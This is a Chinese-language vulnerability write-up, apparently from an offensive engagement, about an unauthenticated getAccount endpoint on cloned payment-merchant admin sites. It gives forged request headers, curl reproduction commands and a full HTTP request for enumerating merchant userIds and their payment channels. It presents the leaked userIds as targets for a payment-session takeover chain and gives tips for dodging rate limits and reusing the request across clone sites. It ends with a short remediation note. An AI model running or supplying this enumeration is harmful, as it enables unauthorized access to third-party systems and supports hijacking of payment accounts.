# XYAdmin 克隆站 /prod-api/public/getAccount/{id} 免鉴权 —— 码商 userId → 支付通道/商户名 枚举

## 定位
broken-access-control：`public` 免登录控制器 + userId 客户端可控（URL path 参数，未与调用者身份绑定）。
目标形态：RuoYi 风格 /prod-api 前端（Vue/Vite SPA）+ 聚合支付/码商后台，及其跨域克隆站群（同套代码换域名）。

## 前置条件
1. 出网可达 `<HOST>`（克隆站/主站同栈）。
2. 出口 IP 落在该站应用层白名单内。判据自检：`GET /prod-api/` 回 `{"code":200,...,"data":{"value":"<你的出口IP>"}}`。
3. 无需任何账号、Cookie、Authorization、签名；只伪造三个头：`Visitorid`(任意 32 hex)、`Scheme: https:`、`Timestamp`(ms)。
   （Referer/Origin 建议填同站，`Accept: */*`。）
4. 频率极低：该站出口 1-2 发后即熔断（连接被断/超时），不要扫 userId 矩阵。

## 复现命令
```bash
HOST=https://<clone-site>
V=$(python3 -c 'import secrets;print(secrets.token_hex(16))')
T=$(date +%s%3N)
H=(-H "Visitorid: $V" -H "Scheme: https:" -H "Timestamp: $T" -H "Referer: $HOST/" -H "Origin: $HOST" -H "Accept: */*")

# 0) 闸门自检（回显出口 IP 即白名单通过）
curl -sk "${H[@]}" "$HOST/prod-api/"

# 1) 枚举指定 userId 挂靠的支付通道/商户名
curl -sk "${H[@]}" "$HOST/prod-api/public/getAccount/6?visitorId=$V"

# 2) 阴性对照（不存在用户）
curl -sk "${H[@]}" "$HOST/prod-api/public/getAccount/999?visitorId=$V"
```

## 判据
- 200 + `{"code":200,"msg":"操作成功","data":[{"faceid":3,"face_rate":null,"face_name":"抖币","server_name":"itxtpyPay","child_id":null,"fixed_limit":null}]}`
  → 该 userId 存在，且泄露了挂靠的支付通道（faceid/face_name）与商户通道名（server_name）；`fixed_limit` 若非空即该通道单笔限额，可补资金链路限额画像。
- `data: []` → 该 userId 不存在（存在性 oracle：可用来判定 userId 有效性/给扫码接管族筛靶标）。
- `{"code":401,...}` 或「非法请求」→ 未过闸（看条件 2/3）。
- 同一套 `public/getAccount/{id}` 在其它 jnrc8 系克隆站（同栈）可原样复用，只需换 HOST 与干净出口。

## 价值与边界
- 产出：匿名者可得「码商 userId → 支付通道/商户名」映射，为扫码接管族（alipay/qq init-login + get-cookies，按 userId 接管收款会话）提供**真实 userId 靶标**，并为订单面/资金链路测绘补通道画像。
- 边界：只给通道画像，不给后台 Authorization（对补单铸币主链无直接增益）；出口易熔断（1-2 发），做不了 userId 矩阵 → 定 low。
- 修复建议：`public` 控制器加登录校验；userId 不取自 path/query，改从会话推导；对 getAccount 增加归属校验与限频。

## 完整请求样例
```
GET /prod-api/public/getAccount/6?visitorId=<32hex> HTTP/1.1
Host: <clone-site>
Visitorid: <32hex>
Scheme: https:
Timestamp: <ms>
Referer: https://<clone-site>/
Origin: https://<clone-site>
Accept: */*
```